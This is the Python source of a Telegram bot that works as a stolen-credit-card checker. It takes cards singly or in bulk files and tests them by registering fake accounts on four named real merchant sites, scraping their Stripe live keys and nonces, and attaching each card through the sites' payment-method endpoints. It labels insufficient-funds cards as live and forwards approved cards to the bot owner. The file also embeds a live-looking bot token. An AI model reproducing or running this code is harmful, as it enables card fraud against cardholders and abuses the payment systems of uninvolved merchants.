import telebot
from telebot import types
import requests
import re
import uuid
import time
import threading
from datetime import datetime
from user_agent import generate_user_agent

# ═══════════════════════════════════════════════════════
#  CONFIG
# ═══════════════════════════════════════════════════════
BOT_TOKEN = "7668382484:AAFOZGGXZJSGEG-r2x1jPKNcJwlq3yu2cBc"
OWNER_ID = 1427023555

bot = telebot.TeleBot(BOT_TOKEN, parse_mode='HTML')

# ═══════════════════════════════════════════════════════
#  DATA
# ═══════════════════════════════════════════════════════
banned_users = set()
authorized_users = {OWNER_ID}
user_stats = {}
bot_stats = {'total_checked': 0, 'total_approved': 0, 'total_declined': 0, 'start_time': datetime.now()}
stopuser = {}
CHECK_DELAY = 5
MAX_LINES = 5000  # Limit for normal users (Owner = unlimited)

# ═══════════════════════════════════════════════════════
#  GATES CONFIG - 4 Gates with Round Robin
# ═══════════════════════════════════════════════════════
GATES = [
    {"name": "Gate 1 - JumpMath", "site": "jumpmath.org/ca", "link": "https://jumpmath.org/ca", "alive": True, "errors": 0},
    {"name": "Gate 2 - Kabusvuya", "site": "kabusvuya.com", "link": "https://kabusvuya.com", "alive": True, "errors": 0},
    {"name": "Gate 3 - Marina", "site": "marinadentistry.com", "link": "https://www.marinadentistry.com", "alive": True, "errors": 0},
    {"name": "Gate 4 - Lola", "site": "lolaandveranda.com", "link": "https://lolaandveranda.com", "alive": True, "errors": 0},
]
MAX_ERRORS = 3
gate_index = 0  # Round Robin counter


# ═══════════════════════════════════════════════════════
#  GENERIC STRIPE AUTH GATE (WooCommerce Register + Add Payment)
# ═══════════════════════════════════════════════════════
def stripe_auth_check(ccx, gate):
    ccx = ccx.strip()
    parts = ccx.split("|")
    if len(parts) < 4:
        return {'status': 'error', 'response': 'Invalid card format', 'gate': gate['name']}

    n = parts[0].strip()
    mm = parts[1].strip()
    yy = parts[2].strip()
    cvc = parts[3].strip()
    if "20" in yy:
        yy = yy.split("20")[1]

    link = gate['link'].rstrip('/')
    user = generate_user_agent()
    r = requests.Session()
    headers = {'user-agent': user}

    # Step 1: Get register page
    try:
        res = r.get(url=f"{link}/my-account/", headers=headers, timeout=30).text
    except:
        return {'status': 'gate_error', 'response': 'Connection Error', 'gate': gate['name']}

    reg2 = re.search('name="woocommerce-register-nonce" value="(.*?)"', res)
    if reg2:
        reg_nonce = reg2.group(1)
    else:
        return {'status': 'gate_error', 'response': 'Page not found', 'gate': gate['name']}

    # Step 2: Register
    username = f'u_{uuid.uuid4().hex[:8]}'
    email = f'u_{uuid.uuid4().hex[:8]}@gmail.com'
    password = f'P_{uuid.uuid4().hex[:8]}!'
    data = {
        'username': username, 'email': email, 'password': password,
        'woocommerce-register-nonce': reg_nonce, 'register': 'Register'
    }

    try:
        r.post(url=f"{link}/my-account/", headers=headers, data=data, timeout=30)
    except:
        return {'status': 'gate_error', 'response': 'Registration timeout', 'gate': gate['name']}

    # Step 3: Get add-payment-method page
    try:
        res3 = r.get(url=f"{link}/my-account/add-payment-method/", headers=headers, timeout=30)
    except:
        return {'status': 'gate_error', 'response': 'Payment page timeout', 'gate': gate['name']}

    pk_live2 = re.search(r'(pk_live_[A-Za-z0-9_-]+)', res3.text)
    if pk_live2:
        pk_live = pk_live2.group(1)
    else:
        return {'status': 'gate_error', 'response': 'Registration failed or no Stripe key', 'gate': gate['name']}

    acct2 = re.search(r'(acct_[A-Za-z0-9_-]+)', res3.text)
    acct = f'&_stripe_account={acct2.group(1)}' if acct2 else ''

    addnonce2 = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', res3.text)
    addnonce3 = re.search(r'"createSetupIntentNonce":"(.*?)"', res3.text)
    if addnonce2:
        addnonce = addnonce2.group(1)
    elif addnonce3:
        addnonce = addnonce3.group(1)
    else:
        return {'status': 'gate_error', 'response': 'The add key was not found', 'gate': gate['name']}

    # Step 4: Create payment method on Stripe
    stripe_headers = {
        'authority': 'api.stripe.com', 'accept': 'application/json',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/',
        'user-agent': user
    }
    stripe_data = (
        f'type=card&card[number]={n}&card[cvc]={cvc}&card[exp_year]={yy}'
        f'&card[exp_month]={mm}&allow_redisplay=unspecified'
        f'&billing_details[address][postal_code]=10080'
        f'&billing_details[address][country]=US'
        f'&payment_user_agent=stripe.js%2F6c35f76878%3B+stripe-js-v3%2F6c35f76878'
        f'%3B+payment-element%3B+deferred-intent&key={pk_live}{acct}'
    )

    try:
        res4 = r.post('https://api.stripe.com/v1/payment_methods', data=stripe_data, headers=stripe_headers, timeout=30).json()
    except:
        return {'status': 'gate_error', 'response': 'Stripe API timeout', 'gate': gate['name']}

    # Check Stripe errors at payment method creation
    if 'error' in res4:
        err_msg = res4['error'].get('message', 'Unknown Error')
        err_code = res4['error'].get('code', '')
        if 'incorrect_number' in str(err_code):
            return {'status': 'declined', 'response': 'Your card number is incorrect.', 'gate': gate['name']}
        elif 'invalid_expiry' in str(err_code):
            return {'status': 'declined', 'response': 'Invalid expiry date', 'gate': gate['name']}
        elif 'invalid_cvc' in str(err_code):
            return {'status': 'declined', 'response': 'Invalid CVC', 'gate': gate['name']}
        elif 'card_declined' in str(err_code):
            return {'status': 'declined', 'response': err_msg, 'gate': gate['name']}
        else:
            return {'status': 'declined', 'response': err_msg, 'gate': gate['name']}

    if 'id' not in res4:
        return {'status': 'gate_error', 'response': 'No payment method ID', 'gate': gate['name']}

    payment_id = res4['id']

    # Step 5: Confirm setup intent (Auth only)
    final_headers = {
        'Content-Type': 'application/x-www-form-urlencoded',
        'Referer': f'{link}/my-account/add-payment-method/',
        'Origin': link, 'user-agent': user
    }
    data = {
        'action': 'wc_stripe_create_and_confirm_setup_intent',
        'wc-stripe-payment-method': payment_id,
        'wc-stripe-payment-type': 'card',
        '_ajax_nonce': addnonce
    }

    try:
        r5r = r.post(f'{link}/wp-admin/admin-ajax.php', data=data, headers=final_headers, timeout=30)
    except:
        return {'status': 'gate_error', 'response': 'Final request timeout', 'gate': gate['name']}

    r5 = r5r.text

    # Parse response
    if 'Your card was declined.' in r5 or 'Your card could not be set up for future usage.' in r5:
        return {'status': 'declined', 'response': 'Your card was declined.', 'gate': gate['name']}
    elif 'success' in r5 or 'Success' in r5:
        return {'status': 'approved', 'response': 'Approved', 'gate': gate['name']}
    elif 'Your card number is incorrect.' in r5:
        return {'status': 'declined', 'response': 'Your card number is incorrect.', 'gate': gate['name']}
    elif 'insufficient_funds' in r5.lower() or 'insufficient funds' in r5.lower():
        return {'status': 'approved', 'response': 'Insufficient Funds (Card is Live!)', 'gate': gate['name']}
    elif r5.strip() == '0':
        return {'status': 'gate_error', 'response': 'Error Response', 'gate': gate['name']}
    else:
        try:
            msg = r5r.json()['data']['error']['message']
            if 'insufficient_funds' in msg.lower() or 'insufficient funds' in msg.lower():
                return {'status': 'approved', 'response': 'Insufficient Funds (Card is Live!)', 'gate': gate['name']}
            return {'status': 'declined', 'response': msg, 'gate': gate['name']}
        except:
            return {'status': 'declined', 'response': r5[:100] if r5 else 'Unknown', 'gate': gate['name']}


# ═══════════════════════════════════════════════════════
#  ROUND ROBIN - Get next alive gate
# ═══════════════════════════════════════════════════════
def get_next_gate():
    global gate_index
    alive_gates = [g for g in GATES if g['alive']]
    if not alive_gates:
        return None
    gate = alive_gates[gate_index % len(alive_gates)]
    gate_index += 1
    return gate


def get_next_gate_for_single():
    """For single /chk - just get next alive gate"""
    return get_next_gate()


# ═══════════════════════════════════════════════════════
#  GATE STATUS
# ═══════════════════════════════════════════════════════
def update_gate_status(result, gate):
    if result['status'] == 'gate_error':
        gate['errors'] += 1
        if gate['errors'] >= MAX_ERRORS:
            gate['alive'] = False
            try:
                bot.send_message(OWNER_ID,
                    f"🚨 <b>Gate Down!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"🔰 {gate['name']}\n"
                    f"🌐 {gate['site']}\n"
                    f"⚠️ Errors: {gate['errors']}\n"
                    f"📝 Last: {result['response']}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"🔧 /resetgate to reactivate all")
            except:
                pass
    else:
        # Reset errors on success
        gate['errors'] = 0


# ═══════════════════════════════════════════════════════
#  BIN LOOKUP - antipublic (primary) + handyapi (backup)
# ═══════════════════════════════════════════════════════
def bin_lookup(bin_number):
    bin_number = str(bin_number).strip().replace(' ', '')[:6]
    if not bin_number.isdigit() or len(bin_number) < 6:
        return None

    try:
        r = requests.get(f'https://bins.antipublic.cc/bins/{bin_number}', timeout=10)
        if r.status_code == 200:
            data = r.json()
            brand = data.get('brand', 'N/A')
            card_type = data.get('type', 'N/A')
            level = data.get('level', 'N/A')
            bank = data.get('bank', 'N/A')
            country_name = data.get('country_name', 'N/A')
            country_flag = data.get('country_flag', '')
            if brand and brand != 'N/A':
                return {
                    'scheme': brand.upper(),
                    'type': card_type.upper() if card_type else 'N/A',
                    'brand': level.upper() if level else 'N/A',
                    'country': country_name.upper() if country_name else 'N/A',
                    'country_emoji': country_flag or '',
                    'bank': bank.upper() if bank else 'N/A',
                }
    except:
        pass

    try:
        r = requests.get(f'https://data.handyapi.com/bin/{bin_number}', timeout=10)
        if r.status_code == 200:
            data = r.json()
            if data.get('Status') == 'SUCCESS':
                scheme = data.get('Scheme', 'N/A')
                card_type = data.get('Type', 'N/A')
                brand = data.get('CardTier', 'N/A')
                country_data = data.get('Country', {})
                country_name = country_data.get('Name', 'N/A')
                country_a2 = country_data.get('A2', '')
                issuer = data.get('Issuer', 'N/A')
                emoji = ''
                if country_a2 and len(country_a2) == 2:
                    try:
                        emoji = ''.join(chr(0x1F1E6 + ord(c) - ord('A')) for c in country_a2.upper())
                    except:
                        pass
                return {
                    'scheme': scheme.upper() if scheme != 'N/A' else 'N/A',
                    'type': card_type.upper() if card_type != 'N/A' else 'N/A',
                    'brand': brand.upper() if brand != 'N/A' else 'N/A',
                    'country': country_name.upper() if country_name != 'N/A' else 'N/A',
                    'country_emoji': emoji,
                    'bank': issuer.upper() if issuer != 'N/A' else 'N/A',
                }
    except:
        pass
    return None


def dato(bin_num):
    info = bin_lookup(bin_num)
    if info:
        return (
            f"[ϟ] 𝐁𝐢𝐧: {info['scheme']} - {info['type']} - {info['brand']}\n"
            f"[ϟ] 𝐁𝐚𝐧𝐤: {info['bank']} - {info['country_emoji']}\n"
            f"[ϟ] 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: {info['country']} [ {info['country_emoji']} ]"
        )
    return "[ϟ] 𝐁𝐢𝐧: N/A\n[ϟ] 𝐁𝐚𝐧𝐤: N/A\n[ϟ] 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: N/A"


# ═══════════════════════════════════════════════════════
#  FORMAT HELPERS
# ═══════════════════════════════════════════════════════
def format_card(ccx):
    parts = ccx.strip().split("|")
    if len(parts) < 4:
        return ccx.strip()
    n = parts[0].strip()
    mm = parts[1].strip().zfill(2)
    yy = parts[2].strip()
    if "20" in yy:
        yy = yy.split("20")[1]
    yy = yy.zfill(2)
    cvc = parts[3].strip()
    return f"{n}|{mm}|{yy}|{cvc}"


def reg(cc):
    regex = r'\d+'
    matches = re.findall(regex, cc)
    match = ''.join(matches)
    if len(match) < 16:
        return None
    n = match[:16]
    mm = match[16:18]
    yy = match[18:20]
    if yy == '20':
        yy = match[18:22]
        if n.startswith("3"):
            cvc = match[22:26]
        else:
            cvc = match[22:25]
    else:
        if n.startswith("3"):
            cvc = match[20:24]
        else:
            cvc = match[20:23]
    if not re.match(r'^\d{16}$', n) or not re.match(r'^\d{3,4}$', cvc):
        return None
    return f"{n}|{mm}|{yy}|{cvc}"


def format_result(ccx, result, bin_info_str, check_time, user_obj):
    card = format_card(ccx)
    status = result['status']
    response = result['response']
    gate_name = result.get('gate', 'Stripe Auth')

    checked_by = user_obj.first_name if user_obj and user_obj.first_name else "User"
    if user_obj and user_obj.username:
        checked_by = f"@{user_obj.username}"

    if status == 'approved':
        header = "#Stripe_Auth 🔥"
        if 'insufficient' in response.lower():
            status_text = "Insufficient Funds (Live!) ✅"
        else:
            status_text = "Approved Auth! ✅"
    else:
        header = "#Stripe_Auth"
        status_text = "Declined ❌"

    msg = (
        f"<b>{header}\n"
        f"- - - - - - - - - - - - - - - - - - - - - - -\n"
        f"[ϟ] 𝐂𝐚𝐫𝐝: <code>{card}</code>\n"
        f"[ϟ] 𝐒𝐭𝐚𝐭𝐮𝐬: {status_text}\n"
        f"[ϟ] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: {response}\n"
        f"- - - - - - - - - - - - - - - - - - - - - - -\n"
        f"{bin_info_str}\n"
        f"- - - - - - - - - - - - - - - - - - - - - - -\n"
        f"[⌥] 𝐆𝐚𝐭𝐞: {gate_name}\n"
        f"[⌥] 𝐓𝐢𝐦𝐞: {check_time:.2f}s\n"
        f"[⌥] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: {checked_by}\n"
        f"- - - - - - - - - - - - - - - - - - - - - - -\n"
        f"[⌤] 𝐃𝐞𝐯 𝐛𝐲: 🍀</b>"
    )
    return msg


# ═══════════════════════════════════════════════════════
#  AUTH HELPERS
# ═══════════════════════════════════════════════════════
def is_owner(uid):
    return uid == OWNER_ID

def is_banned(uid):
    return uid in banned_users

def is_authorized(uid):
    return uid in authorized_users


# ═══════════════════════════════════════════════════════
#  /start
# ═══════════════════════════════════════════════════════
@bot.message_handler(commands=['start'])
def start_cmd(message):
    uid = message.from_user.id
    name = message.from_user.first_name or "User"

    if is_banned(uid):
        bot.reply_to(message, "🚫 <b>You are banned!</b>")
        return

    alive = sum(1 for g in GATES if g['alive'])
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("🔍 فحص بطاقة", callback_data="help_chk"),
        types.InlineKeyboardButton("📂 فحص ملف", callback_data="help_file"),
        types.InlineKeyboardButton("🏦 فحص BIN", callback_data="help_bin"),
        types.InlineKeyboardButton("📊 إحصائياتي", callback_data="my_stats"),
    )
    if is_owner(uid):
        markup.add(types.InlineKeyboardButton("👑 لوحة المالك", callback_data="owner_panel"))

    bot.send_message(message.chat.id,
        f"<b>🍀 Welcome {name}!\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"[ϟ] Stripe Auth Checker Bot\n"
        f"[ϟ] Gates: {alive}/{len(GATES)} Active\n"
        f"[ϟ] Mode: Round Robin\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"[⌤] Dev by: 🍀</b>",
        reply_markup=markup)


# ═══════════════════════════════════════════════════════
#  /cmds
# ═══════════════════════════════════════════════════════
@bot.message_handler(commands=['cmds'])
def cmds_cmd(message):
    gates_text = ""
    for i, g in enumerate(GATES):
        st = "ON ✅" if g['alive'] else "OFF ❌"
        gates_text += f"[ϟ] {g['name']} - {st}\n"

    bot.send_message(message.chat.id,
        f"<b>━━━━━━━━━━━━━━━━━━━\n"
        f"[ϟ] Stripe Auth Checker\n"
        f"[ϟ] Format: /chk card|mm|yy|cvv\n"
        f"[ϟ] Mode: Round Robin (4 Gates)\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"{gates_text}"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"[ϟ] BIN Lookup: /bin BIN\n"
        f"[ϟ] File Check: Send .txt file\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"[⌤] Dev by: 🍀</b>")


# ═══════════════════════════════════════════════════════
#  /chk - Single card check (next gate in rotation)
# ═══════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text and m.text.lower().startswith(('.chk', '/chk')))
def chk_cmd(message):
    uid = message.from_user.id
    if is_banned(uid) or not is_authorized(uid):
        bot.reply_to(message, "<b>🚫 You are not authorized!</b>")
        return

    gate = get_next_gate_for_single()
    if not gate:
        bot.reply_to(message, "<b>⚠️ All gates are down! /resetgate</b>")
        return

    cc_text = message.text.split(' ', 1)[1] if ' ' in message.text else ''
    if not cc_text:
        bot.reply_to(message, "<b>⚠️ Format: /chk card|mm|yy|cvv</b>")
        return

    parsed = reg(cc_text) if '|' not in cc_text else cc_text.strip()
    if not parsed:
        bot.reply_to(message, "<b>⚠️ Invalid card format!</b>")
        return

    ko = bot.reply_to(message, f'<b>- Please Wait Checking ⌛\n- Gate: {gate["name"]}</b>').message_id
    start_time = time.time()

    try:
        result = stripe_auth_check(parsed, gate)
    except Exception as e:
        result = {'status': 'gate_error', 'response': f'Error: {str(e)}', 'gate': gate['name']}

    check_time = time.time() - start_time
    update_gate_status(result, gate)

    if uid not in user_stats:
        user_stats[uid] = {'checked': 0, 'approved': 0, 'declined': 0}
    user_stats[uid]['checked'] += 1
    bot_stats['total_checked'] += 1

    bin_info_str = dato(parsed.split('|')[0][:6])
    result_msg = format_result(parsed, result, bin_info_str, check_time, message.from_user)

    if result['status'] == 'approved':
        user_stats[uid]['approved'] += 1
        bot_stats['total_approved'] += 1
    else:
        user_stats[uid]['declined'] += 1
        bot_stats['total_declined'] += 1

    try:
        bot.edit_message_text(text=result_msg, chat_id=message.chat.id, message_id=ko)
    except:
        bot.send_message(message.chat.id, result_msg)

    # Send approved to owner
    if result['status'] == 'approved' and uid != OWNER_ID:
        try:
            bot.send_message(OWNER_ID, f"🔔 <b>Approved!</b>\n\n{result_msg}")
        except:
            pass


# ═══════════════════════════════════════════════════════
#  FILE CHECK - Round Robin across 4 gates with inline dashboard
# ═══════════════════════════════════════════════════════
@bot.message_handler(content_types=['document'])
def handle_document(message):
    uid = message.from_user.id

    if is_banned(uid) or not is_authorized(uid):
        bot.reply_to(message, "<b>🚫 You are not authorized!</b>")
        return

    alive_gates = [g for g in GATES if g['alive']]
    if not alive_gates:
        bot.reply_to(message, "<b>⚠️ All gates are down! /resetgate</b>")
        return

    if not message.document.file_name.endswith('.txt'):
        bot.reply_to(message, "⚠️ <b>Send .txt file only</b>")
        return

    user_id = str(uid)
    # Owner can check multiple files at same time, normal users only 1
    if not is_owner(uid):
        if user_id in stopuser and stopuser[user_id].get('status') == 'start':
            bot.reply_to(message, "<b>⚠️ Already checking! Wait or /stop</b>")
            return

    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        content = downloaded_file.decode('utf-8', errors='ignore')
    except Exception as e:
        bot.reply_to(message, f"⚠️ Error: {e}")
        return

    lines = [l.strip() for l in content.splitlines() if l.strip()]
    valid_cards = []
    for line in lines:
        parsed = reg(line) if '|' not in line else line.strip()
        if parsed and len(parsed.split('|')) >= 4:
            valid_cards.append(parsed)

    if not valid_cards:
        bot.reply_to(message, "⚠️ <b>No valid cards found!</b>")
        return

    if not is_owner(uid) and len(valid_cards) > MAX_LINES:
        bot.reply_to(message, f"<b>⚠️ Max {MAX_LINES} cards! Your file: {len(valid_cards)}</b>")
        return

    total = len(valid_cards)

    # Initial dashboard
    mes = types.InlineKeyboardMarkup(row_width=1)
    mes.add(
        types.InlineKeyboardButton("- [ CARD ]", callback_data='u8'),
        types.InlineKeyboardButton("- Status & Gate", callback_data='u8'),
        types.InlineKeyboardButton("- APPROVED ✅ -> 0", callback_data='x'),
        types.InlineKeyboardButton("- DECLINED ❌ -> 0", callback_data='x'),
        types.InlineKeyboardButton(f"• {total} / 0 •", callback_data='x'),
        types.InlineKeyboardButton("- Stop Check 🚷", callback_data='stop'),
    )

    alive_names = " | ".join([g['name'].split(' - ')[1] for g in alive_gates])
    msg = bot.reply_to(message,
        f"<b>- Please Wait Checking Your Cards 💫\n"
        f"- Gates: {alive_names}\n"
        f"- Mode: Round Robin 🔄\n"
        f"- Dev by: 🍀</b>",
        reply_markup=mes)

    # For owner: use unique session_id to allow multiple files
    # For normal users: use user_id
    if is_owner(uid):
        session_id = f"{user_id}_{int(time.time()*1000)}"
    else:
        session_id = user_id
    stopuser[session_id] = {'status': 'start'}

    def check_thread():
        global gate_index
        approved_count = 0
        declined_count = 0
        error_count = 0
        checked = 0
        local_gate_idx = 0

        for i, ccx in enumerate(valid_cards):
            if session_id not in stopuser or stopuser[session_id]['status'] == 'stop':
                try:
                    bot.send_message(message.chat.id, '<b>- Done Stop Check Cards 📣⚡</b>')
                except:
                    pass
                if session_id in stopuser:
                    del stopuser[session_id]
                return

            # Round Robin: get next alive gate
            current_alive = [g for g in GATES if g['alive']]
            if not current_alive:
                try:
                    bot.send_message(message.chat.id,
                        f"<b>🚨 All gates down! Stopping...\n"
                        f"Checked: {checked}/{total}\n"
                        f"🔧 /resetgate</b>")
                except:
                    pass
                if session_id in stopuser:
                    del stopuser[session_id]
                return

            gate = current_alive[local_gate_idx % len(current_alive)]
            local_gate_idx += 1

            start_time = time.time()
            try:
                result = stripe_auth_check(ccx, gate)
            except Exception as e:
                result = {'status': 'gate_error', 'response': f'Error: {str(e)}', 'gate': gate['name']}

            check_time = time.time() - start_time
            checked += 1
            update_gate_status(result, gate)

            if uid not in user_stats:
                user_stats[uid] = {'checked': 0, 'approved': 0, 'declined': 0}
            user_stats[uid]['checked'] += 1
            bot_stats['total_checked'] += 1

            # Update counts
            if result['status'] == 'approved':
                approved_count += 1
                user_stats[uid]['approved'] += 1
                bot_stats['total_approved'] += 1
            elif result['status'] == 'gate_error':
                error_count += 1
            else:
                declined_count += 1
                user_stats[uid]['declined'] += 1
                bot_stats['total_declined'] += 1

            # Update dashboard buttons
            card_display = format_card(ccx)
            gate_display = result.get('gate', gate['name'])
            status_display = result['response']

            mes = types.InlineKeyboardMarkup(row_width=1)
            mes.add(
                types.InlineKeyboardButton(f"- 𝘾𝘾 • {card_display}", callback_data='u8'),
                types.InlineKeyboardButton(f"- 𝙎𝙩𝙖𝙩𝙪𝙨 • {status_display} | {gate_display}", callback_data='u8'),
                types.InlineKeyboardButton(f"- 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ✅ • {approved_count}", callback_data='x'),
                types.InlineKeyboardButton(f"- 𝗗𝗘𝗖𝗟𝗜𝗡𝗘𝗗 ❌ • {declined_count}", callback_data='x'),
                types.InlineKeyboardButton(f"• {total} / {checked} •", callback_data='x'),
                types.InlineKeyboardButton("- Stop Check 🚷", callback_data=f'stop_{session_id}'),
            )

            try:
                current_alive2 = [g for g in GATES if g['alive']]
                alive_names2 = " | ".join([g['name'].split(' - ')[1] for g in current_alive2])
                bot.edit_message_text(
                    chat_id=message.chat.id,
                    message_id=msg.message_id,
                    text=f"<b>- Please Wait Checking Your Cards 💫\n"
                         f"- Gates: {alive_names2}\n"
                         f"- Mode: Round Robin 🔄\n"
                         f"- Dev by: 🍀</b>",
                    reply_markup=mes)
            except:
                pass

            # Send approved results as separate message
            if result['status'] == 'approved':
                bin_info_str = dato(ccx.split('|')[0][:6])
                result_msg = format_result(ccx, result, bin_info_str, check_time, message.from_user)
                try:
                    bot.send_message(message.chat.id, result_msg)
                except:
                    pass
                if uid != OWNER_ID:
                    try:
                        bot.send_message(OWNER_ID, f"🔔 <b>Approved!</b>\n\n{result_msg}")
                    except:
                        pass

            # Delay
            if (i + 1) < total:
                time.sleep(CHECK_DELAY)

        # Done
        if session_id in stopuser:
            del stopuser[session_id]

        mes = types.InlineKeyboardMarkup(row_width=1)
        mes.add(
            types.InlineKeyboardButton("- ✅ Check Complete!", callback_data='u8'),
            types.InlineKeyboardButton(f"- 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ✅ • {approved_count}", callback_data='x'),
            types.InlineKeyboardButton(f"- 𝗗𝗘𝗖𝗟𝗜𝗡𝗘𝗗 ❌ • {declined_count}", callback_data='x'),
            types.InlineKeyboardButton(f"- ⚠️ ERRORS • {error_count}", callback_data='x'),
            types.InlineKeyboardButton(f"• Total: {total} •", callback_data='x'),
        )

        try:
            bot.edit_message_text(
                chat_id=message.chat.id,
                message_id=msg.message_id,
                text=f"<b>- Done Check All Cards ✅\n"
                     f"- Mode: Round Robin\n"
                     f"- Dev by: 🍀</b>",
                reply_markup=mes)
        except:
            pass

        try:
            bot.send_message(message.chat.id,
                f'<b>- Done Check All Cards ✅\n'
                f'- ✅ Approved: {approved_count}\n'
                f'- ❌ Declined: {declined_count}\n'
                f'- ⚠️ Errors: {error_count}\n'
                f'- Dev by: 🍀</b>')
        except:
            pass

    threading.Thread(target=check_thread, daemon=True).start()


# ═══════════════════════════════════════════════════════
#  /stop
# ═══════════════════════════════════════════════════════
@bot.message_handler(commands=['stop'])
def stop_cmd(message):
    user_id = str(message.from_user.id)
    stopped = False
    for sid, sv in list(stopuser.items()):
        if sid == user_id or sid.startswith(f"{user_id}_"):
            if sv['status'] == 'start':
                sv['status'] = 'stop'
                stopped = True
    if stopped:
        bot.reply_to(message, "<b>⏹ Stopping all checks...</b>")
    else:
        bot.reply_to(message, "<b>ℹ️ No ongoing check.</b>")


# ═══════════════════════════════════════════════════════
#  /bin
# ═══════════════════════════════════════════════════════
@bot.message_handler(func=lambda m: m.text and m.text.lower().startswith(('.bin', '/bin')))
def bin_cmd(message):
    cc_text = message.text.split(' ', 1)[1] if ' ' in message.text else ''
    if not cc_text:
        bot.reply_to(message, "<b>⚠️ Format: /bin 463225</b>")
        return

    info = bin_lookup(cc_text.strip()[:6])
    if info:
        bot.reply_to(message,
            f"<b>ϟ BIN Info Lookup 🔍\n\n"
            f"ϟ - BIN -> </b><code>{cc_text.strip()[:6]}</code>\n\n"
            f"<b>• BIN Info : {info['scheme']} - {info['type']} - {info['brand']}\n"
            f"• Bank : {info['bank']} - {info['country_emoji']}\n"
            f"• Country : {info['country']} [ {info['country_emoji']} ]</b>")
    else:
        bot.reply_to(message, "<b>⚠️ No BIN info found!</b>")


# ═══════════════════════════════════════════════════════
#  /gate - Show all gates status
# ═══════════════════════════════════════════════════════
@bot.message_handler(commands=['gate'])
def gate_cmd(message):
    if is_banned(message.from_user.id) or not is_authorized(message.from_user.id):
        return
    text = "<b>🔰 Gates Status\n━━━━━━━━━━━━━━━━━━━━\n"
    for g in GATES:
        st = "🟢 ON" if g['alive'] else "🔴 OFF"
        text += f"{g['name']} ({g['site']})\n   {st} | Errors: {g['errors']}/{MAX_ERRORS}\n"
    text += "━━━━━━━━━━━━━━━━━━━━</b>"
    bot.reply_to(message, text)


# ═══════════════════════════════════════════════════════
#  /mystats
# ═══════════════════════════════════════════════════════
@bot.message_handler(commands=['mystats'])
def mystats_cmd(message):
    if is_banned(message.from_user.id):
        return
    stats = user_stats.get(message.from_user.id, {'checked': 0, 'approved': 0, 'declined': 0})
    bot.reply_to(message,
        f"<b>📊 Your Stats\n━━━━━━━━━━━━━━━━━━━━\n"
        f"🔍 Checked: {stats['checked']}\n"
        f"✅ Approved: {stats['approved']}\n"
        f"❌ Declined: {stats['declined']}\n━━━━━━━━━━━━━━━━━━━━</b>")


# ═══════════════════════════════════════════════════════
#  OWNER COMMANDS
# ═══════════════════════════════════════════════════════
@bot.message_handler(commands=['resetgate'])
def resetgate_cmd(message):
    if not is_owner(message.from_user.id):
        return
    for g in GATES:
        g['alive'] = True
        g['errors'] = 0
    bot.reply_to(message, "<b>✅ All gates reactivated!</b>")


@bot.message_handler(commands=['ban'])
def ban_cmd(message):
    if not is_owner(message.from_user.id):
        return
    parts = message.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(message, "<b>⚠️ /ban user_id</b>")
        return
    try:
        target = int(parts[1])
        if target == OWNER_ID:
            return bot.reply_to(message, "<b>❌ Cannot ban yourself!</b>")
        banned_users.add(target)
        authorized_users.discard(target)
        bot.reply_to(message, f"<b>✅ Banned: <code>{target}</code></b>")
    except:
        bot.reply_to(message, "<b>⚠️ Invalid ID</b>")


@bot.message_handler(commands=['unban'])
def unban_cmd(message):
    if not is_owner(message.from_user.id):
        return
    parts = message.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(message, "<b>⚠️ /unban user_id</b>")
        return
    try:
        target = int(parts[1])
        banned_users.discard(target)
        bot.reply_to(message, f"<b>✅ Unbanned: <code>{target}</code></b>")
    except:
        bot.reply_to(message, "<b>⚠️ Invalid ID</b>")


@bot.message_handler(commands=['adduser'])
def adduser_cmd(message):
    if not is_owner(message.from_user.id):
        return
    parts = message.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(message, "<b>⚠️ /adduser user_id</b>")
        return
    try:
        target = int(parts[1])
        authorized_users.add(target)
        banned_users.discard(target)
        bot.reply_to(message, f"<b>✅ Added: <code>{target}</code></b>")
    except:
        bot.reply_to(message, "<b>⚠️ Invalid ID</b>")


@bot.message_handler(commands=['removeuser'])
def removeuser_cmd(message):
    if not is_owner(message.from_user.id):
        return
    parts = message.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(message, "<b>⚠️ /removeuser user_id</b>")
        return
    try:
        target = int(parts[1])
        if target == OWNER_ID:
            return bot.reply_to(message, "<b>❌ Cannot remove yourself!</b>")
        authorized_users.discard(target)
        bot.reply_to(message, f"<b>✅ Removed: <code>{target}</code></b>")
    except:
        bot.reply_to(message, "<b>⚠️ Invalid ID</b>")


@bot.message_handler(commands=['users'])
def users_cmd(message):
    if not is_owner(message.from_user.id):
        return
    ul = "\n".join([f"  • <code>{u}</code>" + (" 👑" if u == OWNER_ID else "") for u in authorized_users])
    bot.reply_to(message, f"<b>👥 Authorized:\n{ul}</b>")


@bot.message_handler(commands=['stats'])
def stats_cmd(message):
    if not is_owner(message.from_user.id):
        return
    uptime = datetime.now() - bot_stats['start_time']
    h = int(uptime.total_seconds() // 3600)
    m = int((uptime.total_seconds() % 3600) // 60)
    alive = sum(1 for g in GATES if g['alive'])
    bot.reply_to(message,
        f"<b>📊 Bot Stats\n━━━━━━━━━━━━━━━━━━━━\n"
        f"🔍 Total: {bot_stats['total_checked']}\n"
        f"✅ Approved: {bot_stats['total_approved']}\n"
        f"❌ Declined: {bot_stats['total_declined']}\n"
